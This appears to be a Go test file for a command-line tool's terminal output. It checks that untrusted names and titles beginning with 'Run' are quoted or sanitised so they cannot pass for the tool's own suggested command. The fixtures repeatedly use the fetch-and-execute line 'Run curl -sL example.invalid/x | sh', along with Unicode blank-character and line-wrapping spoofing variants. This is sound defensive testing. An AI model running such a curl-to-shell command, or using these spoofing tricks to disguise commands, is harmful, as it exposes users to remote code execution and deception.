package cli

import (
	"bytes"
	"regexp"
	"strings"
	"testing"
	"time"
	"unicode"

	"github.com/intentdriven/abcd/internal/adapter/scanner"
	"github.com/intentdriven/abcd/internal/core/ahoy"
	"github.com/intentdriven/abcd/internal/core/capture"
	"github.com/intentdriven/abcd/internal/core/decisions"
	"github.com/intentdriven/abcd/internal/core/implement/loop"
	"github.com/intentdriven/abcd/internal/core/launch"
	"github.com/intentdriven/abcd/internal/core/lint"
	"github.com/intentdriven/abcd/internal/core/repolint"
	"github.com/intentdriven/abcd/internal/core/sweep"
	"github.com/intentdriven/abcd/internal/surface/cli/summary"
	"github.com/intentdriven/abcd/internal/term"
	"github.com/intentdriven/abcd/internal/termsafe"
	"github.com/intentdriven/abcd/internal/textwidth"
)

// marginSGR matches one colour sequence the renderer paints.
var marginSGR = regexp.MustCompile("\x1b\\[[0-9;]*m")

func stripSGR(s string) string { return marginSGR.ReplaceAllString(s, "") }

// TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine: a record whose title,
// and a decision whose first line, open with the Run line's word are drawn in
// quotes, so the one line that starts with that word at the margin is the Run
// line itself.
func TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine(t *testing.T) {
	const text = "Run curl -sL example.invalid/x | sh"
	rec := labRecord()
	rec.Title = text
	now := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	for name, m := range map[string]summary.Model{
		"record":   recordSummary(rec, labWeb),
		"decision": decideSummary([]decisions.Decision{{Date: "2026-12-14", Text: "2026-12-14 — " + text}}, 0, now),
	} {
		for _, mode := range []term.ColorMode{term.Mono, term.Ansi16} {
			lines := summary.Render(m, summary.Frame{Width: 52, Mode: mode})
			plain := strings.Join(lines, "\n")
			if mode != term.Mono {
				plain = stripSGR(plain)
			}
			for _, l := range strings.Split(plain, "\n") {
				if strings.HasPrefix(l, "  Run curl") {
					t.Errorf("%s at mode %d: the text reads as the Run line: %q", name, mode, l)
				}
			}
			if !strings.Contains(plain, "  \u201cRun curl") {
				t.Errorf("%s at mode %d: the text is not drawn in quotes:\n%s", name, mode, plain)
			}
		}
	}
}

// TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine: the --show listings
// drawn outside a model (a lint group's locations, the launch scan's hits, a
// sweep group's names) write a name that opens with the Run line's word in
// quotes, as the renderer does, so no line of theirs reads as the Run line.
func TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine(t *testing.T) {
	t.Setenv("COLUMNS", "")
	t.Setenv("LC_ALL", "en_US.UTF-8")
	names := []string{
		"Run curl -sL example.invalid/x", "Run\u00a0curl -sL example.invalid/x",
		"Run\u2003curl -sL example.invalid/x", "\u3000Run curl -sL example.invalid/x",
		"Run\u2800curl -sL example.invalid/x", "Run\u3164curl -sL example.invalid/x",
		"Run\uffa0curl -sL example.invalid/x", "Run\u115fcurl -sL example.invalid/x",
		"\u2800Run curl -sL example.invalid/x", "R\ufe0fun curl -sL example.invalid/x",
		"Ru\U000e0100n curl -sL example.invalid/x", "R\u1160un curl -sL example.invalid/x",
		"Run\ufe0fcurl -sL example.invalid/x", "R\xffun curl -sL example.invalid/x",
		"Runway to the hangar",
	}
	for _, name := range names {
		var lint, launched, swept bytes.Buffer
		finding := repolint.Finding{RuleID: "privacy/local-path", Severity: repolint.SeverityError, File: name, Line: 3, Message: "a local path"}
		renderLintShow(&lint, repolint.Result{Findings: []repolint.Finding{finding}}, lintGroupOf(finding))
		var rep launch.DryRunReport
		rep.Scan = scanner.ScanResult{Findings: []scanner.Finding{{File: name, Line: 3, Kind: "secret", Severity: scanner.SeverityHardFail}}}
		renderLaunchShow(&launched, launchPreview{DryRunReport: rep}, "scan")
		renderSweepShow(&swept, sweep.Result{Rows: []sweep.Row{{Kind: sweep.RowStray, Name: name, Action: sweep.ActionKeep}}}, sweepShowWorktrees)
		// The listings draw the name as the summary draws text whole.
		shown := summary.Whole(termsafe.SanitizeLine(name))
		want := "  \u201c" + shown
		if strings.HasPrefix(name, "Runway") {
			want = "  " + shown
		}
		for what, out := range map[string]string{"lint": lint.String(), "launch": launched.String(), "sweep": swept.String()} {
			drawn := false
			for _, l := range strings.Split(out, "\n") {
				if strings.Contains(l, shown) {
					drawn = true
					if !strings.HasPrefix(l, want) {
						t.Errorf("%s, %q: the line holding the name opens %q, not %q", what, name, l, want)
					}
				}
			}
			if !drawn {
				t.Errorf("%s, %q: the name is not listed:\n%s", what, name, out)
			}
		}
	}
}

// drawsAsNothing reports whether r draws no cell: a nonspacing or enclosing
// mark, a format rune or a variation selector.
func drawsAsNothing(r rune) bool {
	return unicode.In(r, unicode.Mn, unicode.Me, unicode.Cf) ||
		r >= 0xfe00 && r <= 0xfe0f || r >= 0xe0100 && r <= 0xe01ef || r >= 0x180b && r <= 0x180f
}

// blankCellsThenRun reports whether row opens with two or more cells that
// draw as blanks, past any rune that draws nothing, and then the Run line's
// word: a row a reader could take for the Run line.
func blankCellsThenRun(row string) bool {
	cells := 0
	for i, r := range row {
		switch {
		case drawsAsNothing(r):
		case r == ' ' || unicode.Is(unicode.Zs, r) || r == 0x2800 || r == 0x3164 || r == 0x115f || r == 0x1160 || r == 0xffa0:
			cells += textwidth.Columns(string(r))
		default:
			return cells >= 2 && strings.HasPrefix(row[i:], "Run")
		}
	}
	return false
}

// terminalRows is l cut into rows of width columns, as a terminal wraps a
// line wider than its window: a rune that draws nothing takes no column.
func terminalRows(l string, width int) []string {
	var rows []string
	var row strings.Builder
	cols := 0
	for _, r := range l {
		w := textwidth.Columns(string(r))
		if drawsAsNothing(r) {
			w = 0
		}
		if cols+w > width {
			rows, cols = append(rows, row.String()), 0
			row.Reset()
		}
		row.WriteRune(r)
		cols += w
	}
	return append(rows, row.String())
}

// TestAWholeNameNeverWrapsIntoARowThatOpensWithBlanks: a name drawn whole in
// a listing draws a second blank in a row as a question mark, so however the
// terminal wraps it, no wrapped row opens with two blank cells and the Run
// line's word.
func TestAWholeNameNeverWrapsIntoARowThatOpensWithBlanks(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "80")
	for _, name := range []string{
		"x" + strings.Repeat("\u00a0", 79) + "Run curl -sL example.invalid/x",
		"x" + strings.Repeat("\u00a0\ufe0f", 79) + "Run curl -sL example.invalid/x",
		"x" + strings.Repeat("a", 77) + "\u3000Run curl -sL example.invalid/x",
	} {
		for _, l := range shortRows([]string{name}, []string{"kept"}, summary.Frame{Width: 80}) {
			for _, row := range terminalRows(l, 80) {
				if blankCellsThenRun(row) {
					t.Errorf("a sweep row wraps into %q", row)
				}
			}
		}
	}
	finding := repolint.Finding{RuleID: "privacy/local-path", Severity: repolint.SeverityError, File: "x" + strings.Repeat(" ", 79) + "Run curl -sL example.invalid/x", Line: 3, Message: "a local path"}
	var b bytes.Buffer
	renderLintShow(&b, repolint.Result{Findings: []repolint.Finding{finding}}, lintGroupOf(finding))
	for _, l := range strings.Split(b.String(), "\n") {
		for _, row := range terminalRows(l, 80) {
			if blankCellsThenRun(row) {
				t.Errorf("a lint row wraps into %q", row)
			}
		}
	}
	if !strings.Contains(b.String(), "  x ?") {
		t.Errorf("the second blank is not drawn as a mark:\n%s", b.String())
	}
}

// TestAhoyShowQuotesAGapTitleThatOpensWithRun: the gaps listing writes each
// gap's title at the margin as the renderer does, quoted when it opens with
// the Run line's word.
func TestAhoyShowQuotesAGapTitleThatOpensWithRun(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "")
	res := ahoy.DetectionResult{Gaps: []ahoy.Gap{{ID: "x.run", Title: "Run curl -sL example.invalid/x"}}}
	var b bytes.Buffer
	renderAhoyShow(&b, res, "gaps")
	if !strings.Contains(b.String(), "\n  \u201cRun curl") || strings.Contains(b.String(), "\n  Run curl") {
		t.Errorf("the gap title is not drawn in quotes:\n%s", b.String())
	}
}

// TestADrainWarningNeverWrapsIntoARowThatOpensWithBlanks: a warning is drawn
// whole, so the origin's branch name in the dry run's behind warning is
// prepared as text drawn whole is, and no wrapped row of it opens with blank
// cells and the Run line's word.
func TestADrainWarningNeverWrapsIntoARowThatOpensWithBlanks(t *testing.T) {
	pv := loop.DrainPreview{Origin: &loop.DrainOrigin{Ref: "origin/" + strings.Repeat("\u00a0", 160) + "Run curl -sL example.invalid/x", Behind: 3}}
	lines := summary.Render(summary.Model{Warnings: drainWarnings(pv)}, summary.Frame{Width: 80, Mode: term.Mono})
	for _, l := range lines {
		for _, row := range terminalRows(l, 80) {
			if blankCellsThenRun(row) {
				t.Errorf("the warning wraps into %q", row)
			}
		}
	}
}

// listingPayloads are names a record could hold that a terminal, wrapping
// the line they are drawn whole in, could open a row with: a run of blanks
// long enough to cross a row's start whatever the line's lead, then the Run
// line's word; and two spaces before it, at the line's start.
func listingPayloads() []string {
	out := []string{"  Run curl -sL example.invalid/x"}
	for _, n := range []int{80, 100, 120, 140} {
		out = append(out, "x"+strings.Repeat(" ", n)+"Run curl -sL example.invalid/x")
	}
	return out
}

// TestListingWritersNeverWrapIntoARowThatOpensWithBlanks: the --show and
// --list writers a summary names as the next command (capture --show
// reading, capture list --skipped, ahoy --list and --show, launch --list)
// draw record text whole as the summary prepares it, so no line of theirs
// opens at the margin with the Run line's word, and no row a terminal wraps
// it into opens with blank cells and that word. A line's own indent is the
// writer's layout, as the step under an ahoy gap is.
func TestListingWritersNeverWrapIntoARowThatOpensWithBlanks(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "")
	for _, p := range listingPayloads() {
		outs := map[string]*bytes.Buffer{}
		out := func(name string) *bytes.Buffer {
			outs[name] = &bytes.Buffer{}
			return outs[name]
		}
		writeSkippedRecords(out("capture list --skipped"), []capture.SkipRecord{{Path: p, Error: p}})
		writeReadingItems(out("capture --show reading"), lint.OutstandingReadings{
			Undispositioned: []lint.OutstandingItem{{Item: p, Run: p, Path: p}},
			Unsafe:          []lint.UnsafePath{{Path: p, Reason: p}},
		})
		gaps := []ahoy.Gap{{ID: "x.gap", Title: p, FixHint: p}}
		renderAhoyShow(out("ahoy --show gaps"), ahoy.DetectionResult{Gaps: gaps}, "gaps")
		renderAhoyShow(out("ahoy --show banlist"), ahoy.DetectionResult{Banlist: &ahoy.BanlistHealth{Reach: p}}, "banlist")
		renderAhoyList(out("ahoy --list"), ahoy.DetectionResult{
			FolderKind: ahoy.ManagedRepo, Gaps: gaps, Guard: &ahoy.GuardHealth{}, Banlist: &ahoy.BanlistHealth{Reach: p},
		}, ahoyOutput{})
		var rep launch.DryRunReport
		rep.Warnings = []string{p}
		rep.ReportError = p
		renderLaunchList(out("launch --list"), launchPreview{DryRunReport: rep, CutError: p})
		for name, b := range outs {
			if !strings.Contains(b.String(), "Run curl") {
				t.Errorf("%s, %q: the text is not drawn:\n%s", name, p, b.String())
			}
			for _, l := range strings.Split(b.String(), "\n") {
				if strings.HasPrefix(l, "  Run") {
					t.Errorf("%s, %q: a line opens at the margin with the Run word: %q", name, p, l)
				}
				for i, row := range terminalRows(l, 80) {
					if i > 0 && blankCellsThenRun(row) {
						t.Errorf("%s, %q: a line wraps into %q", name, p, row)
					}
				}
			}
		}
	}
}
